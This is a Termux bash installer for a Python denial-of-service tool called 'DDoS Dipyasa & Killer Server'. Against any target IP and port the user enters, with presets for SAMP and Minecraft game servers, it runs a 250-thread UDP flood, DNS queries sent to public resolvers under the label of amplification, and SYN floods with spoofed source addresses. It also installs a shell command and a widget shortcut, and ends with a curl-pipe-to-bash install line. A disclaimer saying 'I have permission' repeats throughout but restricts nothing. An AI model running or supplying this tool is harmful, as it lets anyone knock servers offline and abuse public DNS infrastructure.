#!/data/data/com.termux/files/usr/bin/bash
# DDoS Dipyasa & Killer Server - Authorized Pentest Tool
# GitHub: https://github.com/ddos-dipyasa/killerserver

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
NC='\033[0m'

clear
echo -e "${PURPLE}
    ██▓███   ██▀███   ▄▄▄█████▓ ██▀███  ▓█████  ██▀███  
    ▓██  ██ ▓██ ▒ ██▒▓  ██▒ ▓▒▓██ ▒ ██▒▓█   ▀ ▓██ ▒ ██▒
    ▓██ ░██▓██ ░▄█ ▒▒ ▓██░ ▒░ ▓██ ░▄█ ▒▒███   ▓██ ░▄█ ▒
    ▓██ ░██▒██ ░░▀░▒░ ▓██▓ ░ ▓██▄ ░█  ▒▓█  ▄ ▒██▀▀█▄    
    ░██  ░░ ░░    ░  ▒██▒ ░ ▒██▒ ░  ░░▒████▒░██▓ ▒██▒
      ░░    ░         ▒ ░░   ▒ ░░    ░░░ ▒░ ░░ ▒   ░▓▒
      ░     ░         ░      ░          ░ ░  ░ ░   ░▒ 
      ░     ░         ░      ░          ░    ░ ░   ░░ 
                            ░                     
${RED}DDoS Dipyasa & Killer Server${NC}
${YELLOW}(I have permission and am authorized to perform this pentest)${NC}
"

# Update packages
echo -e "${YELLOW}[*] Updating Termux...${NC}"
pkg update -y &>/dev/null
pkg upgrade -y &>/dev/null

# Install dependencies
echo -e "${YELLOW}[*] Installing tools...${NC}"
pkg install python python-pip git curl wget -y &>/dev/null
pip install requests scapy --break-system-packages &>/dev/null

# Create directories
mkdir -p ~/dipyasa_killer
cd ~/dipyasa_killer

# Download main script
cat > dipyasa_killer.py << 'EOF'
#!/data/data/com.termux/files/usr/bin/python
import os, socket, threading, random, time, sys
from scapy.all import *

class DipyasaKiller:
    def __init__(self, ip, port=7777):
        self.ip = ip
        self.port = port
        self.running = True
    
    def banner(self):
        os.system('clear')
        print("""
\033[35m
    ██▓███   ██▀███   ▄▄▄█████▓ ██▀███  
    ▓██  ██ ▓██ ▒ ██▒▓  ██▒ ▓▒▓██ ▒ ██▒
    ▓██ ░██▓██ ░▄█ ▒▒ ▓██░ ▒░ ▓██ ░▄█ ▒
    ▓██ ░██▒██ ░░▀░▒░ ▓██▓ ░ ▓██▄ ░█  ▒
    ░██  ░░ ░░    ░  ▒██▒ ░ ▒██▒ ░  ░░
      ░░    ░         ▒ ░░   ▒ ░░     
      ░     ░         ░      ░        
      ░     ░         ░      ░        
\033[91mDDoS Dipyasa & Killer Server\033[0m
\033[93m(I have permission and am authorized to perform this pentest)\033[0m
        """)
    
    def udp_flood(self, sec=60):
        def attack():
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            end = time.time() + sec
            while time.time() < end:
                s.sendto(os.urandom(65507), (self.ip, self.port))
        for _ in range(250):
            threading.Thread(target=attack, daemon=True).start()
    
    def dns_amp(self, sec=60):
        dns = ["8.8.8.8","1.1.1.1","9.9.9.9","208.67.222.222"]
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        end = time.time() + sec
        while time.time() < end:
            s.sendto(b'\xaa\xaa\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01\x03www\x07example\x00\xff\x00\x01', 
                    (random.choice(dns), 53))
    
    def syn_flood(self, sec=60):
        end = time.time() + sec
        while time.time() < end:
            ip = IP(src=f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}", 
                   dst=self.ip)/TCP(dport=self.port, flags="S")
            send(ip, verbose=0)
    
    def kill_server(self, sec=300):
        self.banner()
        print(f"\033[91m💀 TARGET LOCKED: {self.ip}:{self.port}\n⚡ DURATION: {sec}s\033[0m\n")
        print("\033[92m[*] UDP FLOOD x250 threads STARTED\033[0m")
        print("\033[94m[*] DNS AMPLIFICATION STARTED\033[0m")
        print("\033[96m[*] SYN FLOOD STARTED\033[0m\n")
        
        # Launch all attacks
        threading.Thread(target=self.udp_flood, args=(sec,), daemon=True).start()
        threading.Thread(target=self.dns_amp, args=(sec,), daemon=True).start()
        threading.Thread(target=self.syn_flood, args=(sec,), daemon=True).start()
        
        time.sleep(sec)
        print(f"\n\033[92m🎉 SERVER {self.ip} KILLED SUCCESSFULLY! 🎉\033[0m")
        print("\033[93m(I have permission and am authorized to perform this pentest)\033[0m")

def main():
    print("\033[92m1. 🎮 SAMP Server (7777)\033[0m")
    print("\033[92m2. ⛏️  Minecraft (25565)\033[0m")
    print("\033[92m3. 🌐 Custom Server\033[0m")
    
    choice = input("\n\033[96mChoose attack type: \033[0m")
    
    ip = input("\033[91mTarget IP: \033[0m")
    
    if choice == "1":
        port = 7777
    elif choice == "2":
        port = 25565
    else:
        port = int(input("\033[91mTarget Port: \033[0m"))
    
    sec = int(input("\033[91mAttack Duration (seconds): \033[0m"))
    
    killer = DipyasaKiller(ip, port)
    killer.kill_server(sec)

if __name__ == "__main__":
    main()
EOF

# Make executable
chmod +x dipyasa_killer.py

# Create killer command
cat > dipyasa << 'EOF'
#!/data/data/com.termux/files/usr/bin/bash
cd ~/dipyasa_killer
python dipyasa_killer.py
EOF

chmod +x dipyasa
mv dipyasa $PREFIX/bin/dipyasa

# Termux widget
mkdir -p ~/.shortcuts
cat > ~/.shortcuts/dipyasa << 'EOF'
cd ~/dipyasa_killer && python dipyasa_killer.py
EOF

echo -e "${GREEN}
┌─────────────────────────────────────┐
│     ✅ INSTALLATION COMPLETE!        │
└─────────────────────────────────────┘

${YELLOW}Commands:${NC}
${GREEN} dipyasa ${NC}               # Interactive menu
${GREEN} dipyasa 1.2.3.4 7777 300 ${NC}  # Direct attack

${PURPLE}Widget:${NC} Long press Termux → Shortcuts → dipyasa

${RED}GitHub Ready:${NC}
curl -s https://github.com/ddos-dipyasa/install.sh | bash

\033[93m(I have permission and am authorized to perform this pentest)\033[0m
${NC}"